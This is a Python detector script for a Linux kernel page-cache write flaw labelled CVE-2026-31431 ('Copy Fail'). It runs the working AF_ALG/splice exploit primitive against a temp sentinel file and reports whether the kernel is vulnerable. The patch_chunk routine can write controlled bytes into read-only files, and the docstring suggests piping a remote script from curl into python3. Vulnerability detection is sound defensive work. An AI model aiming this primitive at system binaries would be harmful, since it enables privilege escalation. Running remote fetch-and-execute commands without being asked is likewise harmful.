#!/usr/bin/env python3
"""
copy-fail-check  --  non-destructive runtime detector for CVE-2026-31431.

What this does
==============
Creates a temporary file containing a known sentinel string, then drives the
same AF_ALG + splice() page-cache mutation primitive that the public Copy Fail
exploit uses, but against the temp file's OWN page cache. Reads the file back.
If the sentinel bytes were rewritten without the on-disk inode ever being
modified, the running kernel is in the affected window for CVE-2026-31431.

What this does NOT do
=====================
- Does not touch /usr/bin/su, /etc/passwd, or any other system file.
- Does not require root, capabilities, or special device access.
- Does not write a payload to disk anywhere.
- Does not load any kernel module. If algif_aead is not already loaded the
  AF_ALG bind() will fail and the check will exit cleanly as "not exploitable
  in this environment".

The temp file lives under the system temp directory (typically /tmp), is
created with mode 0600 (only the running user can open it), and is unlinked
on exit. The page-cache mutation evaporates with the inode.

Exit codes
==========
    100  kernel is VULNERABLE  -- CI step should fail
      0  kernel is not vulnerable, OR the AF_ALG path is unreachable here
      1  the check could not run (Python too old, unexpected error)

Use in CI
=========
GitHub Actions:
    - uses: ANIMARUM-Cyber/copy-fail-check@v1

GitLab CI / one-liner, feel free to grap this into your own domain or use the one below that we provide:
    curl -fsSL https://raw.githubusercontent.com/ANIMARUM-Cyber/copy-fail-check/main/check.py | python3 -

Self-hosted shell:
    python3 check.py

Credits
=======
Discovery and original disclosure of CVE-2026-31431: Theori / Xint
Public canonical writeup:                            https://copy.fail
Public C reimplementation:                           Tony Gies
This Python detector:                                ANIMARUM Cyber Team
                                                     https://animarum.se/

License: MIT (see LICENSE).
"""

import errno
import os
import socket
import sys
import tempfile

# AF_ALG and SOL_ALG constants are not exposed by Python's socket module.
AF_ALG = 38
SOL_ALG = 279

ALG_SET_KEY = 1
ALG_SET_AEAD_AUTHSIZE = 5
ALG_SET_OP = 3
ALG_SET_IV = 2
ALG_SET_AEAD_ASSOCLEN = 4
ALG_OP_DECRYPT = 0

# Authencesn key blob, rtnetlink-shaped:
#   u16 rta_len      = 0x0008  (host-endian, LE on x86)
#   u16 rta_type     = 0x0001  (host-endian)
#   __be32 enckeylen = 16      (kernel declares this BIG-endian)
#   16 bytes HMAC-SHA-256 auth key  (zeros; value is irrelevant)
#   16 bytes AES-128 enc key        (zeros; value is irrelevant)
# The kernel only needs setkey() to succeed so subsequent sendmsg/splice
# operations are accepted. Cipher output never has to be correct.
KEY = bytes.fromhex("0800010000000010") + b"\x00" * 32


def patch_chunk(file_fd: int, offset: int, four: bytes) -> None:
    """Issue one bogus AEAD-decrypt that writes `four` (4 bytes) into the
    page cache of `file_fd` at byte `offset`. The decrypt fails authentication;
    the page-cache write has already happened by the time auth is checked."""
    if len(four) != 4:
        raise ValueError("patch_chunk writes exactly 4 bytes")

    ctrl = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    ctrl.bind(("aead", "authencesn(hmac(sha256),cbc(aes))"))
    ctrl.setsockopt(SOL_ALG, ALG_SET_KEY, KEY)
    ctrl.setsockopt(SOL_ALG, ALG_SET_AEAD_AUTHSIZE, None, 4)
    op, _ = ctrl.accept()
    try:
        # AAD layout: 4 filler bytes followed by the 4 controlled payload bytes.
        # The authencesn template's ESN scratch write copies AAD[4:8] to
        # destination[assoclen + cryptlen .. +4], which under the in-place
        # optimization corresponds to the splice'd page-cache page.
        aad = b"AAAA" + four

        op.sendmsg(
            [aad],
            [
                (SOL_ALG, ALG_SET_OP, ALG_OP_DECRYPT.to_bytes(4, "little")),
                (SOL_ALG, ALG_SET_IV, (16).to_bytes(4, "little") + b"\x00" * 16),
                (SOL_ALG, ALG_SET_AEAD_ASSOCLEN, (8).to_bytes(4, "little")),
            ],
            socket.MSG_MORE,
        )

        r, w = os.pipe()
        try:
            # Splice always starts at file offset 0. The (offset + 4)-byte
            # prefix becomes the input scatterlist; the destination scatterlist
            # is the same pages because of the 2017 in-place optimization.
            os.splice(file_fd, w, offset + 4, offset_src=0)
            os.splice(r, op.fileno(), offset + 4)
            try:
                op.recv(8 + offset)
            except OSError:
                # Auth verification rejects the request; the 4-byte write
                # has already landed in the destination page-cache page.
                pass
        finally:
            os.close(r)
            os.close(w)
    finally:
        op.close()
        ctrl.close()


def _af_alg_unreachable(e: OSError) -> bool:
    """Return True if `e` indicates the AF_ALG path is structurally
    blocked in this environment (seccomp, missing module, missing
    capability) rather than the kernel being patched."""
    return e.errno in (
        errno.EAFNOSUPPORT,  # 97  -- AF_ALG not supported (no kernel CRYPTO_USER_API)
        errno.EACCES,  # 13  -- bind/socket denied (seccomp, LSM)
        errno.EPERM,  # 1   -- operation not permitted
        errno.ENOENT,  # 2   -- algif_aead module not loaded; cipher unknown
        errno.ENOSYS,  # 38  -- splice() unavailable (very unusual)
    )


def main() -> int:
    if sys.version_info < (3, 10):
        print(
            "[?] requires Python 3.10+ (os.splice was added in 3.10)", file=sys.stderr
        )
        return 1

    sentinel_initial = b"init" + b"\x00" * 28
    sentinel_target = b"vuln"

    fd_w, path = tempfile.mkstemp(prefix="cfcheck-")
    try:
        os.write(fd_w, sentinel_initial)
        os.fsync(fd_w)
        os.close(fd_w)
        os.sync()

        # Re-read the file so the page cache is populated from disk.
        with open(path, "rb") as f:
            f.read(len(sentinel_initial))

        fd_r = os.open(path, os.O_RDONLY)
        try:
            try:
                patch_chunk(fd_r, 0, sentinel_target)
            except OSError as e:
                if _af_alg_unreachable(e):
                    print(
                        f"[+] AF_ALG path not reachable in this environment "
                        f"({e}); not exploitable from this context"
                    )
                    return 0
                print(f"[?] AF_ALG primitive failed unexpectedly: {e}", file=sys.stderr)
                return 1
        finally:
            os.close(fd_r)

        with open(path, "rb") as f:
            after = f.read(len(sentinel_target))

        if after == sentinel_target:
            print("[!] VULNERABLE")
            print(
                "    Kernel is in the affected window for CVE-2026-31431 (Copy Fail)."
            )
            print(
                "    The page cache of a read-only file was rewritten via AF_ALG+splice."
            )
            print("    Patch the kernel, or disable the algif_aead module:")
            print(
                "      echo 'install algif_aead /bin/false' "
                "> /etc/modprobe.d/disable-algif-aead.conf"
            )
            print("      rmmod algif_aead 2>/dev/null || true")
            print("    Disclosure: https://copy.fail")
            return 100

        print(
            f"[+] not vulnerable: page cache unchanged "
            f"(read {bytes(after)!r}, expected unchanged "
            f"{sentinel_initial[: len(sentinel_target)]!r})"
        )
        return 0

    except OSError as e:
        print(f"[?] check could not run: {e}", file=sys.stderr)
        return 1
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass


if __name__ == "__main__":
    sys.exit(main())
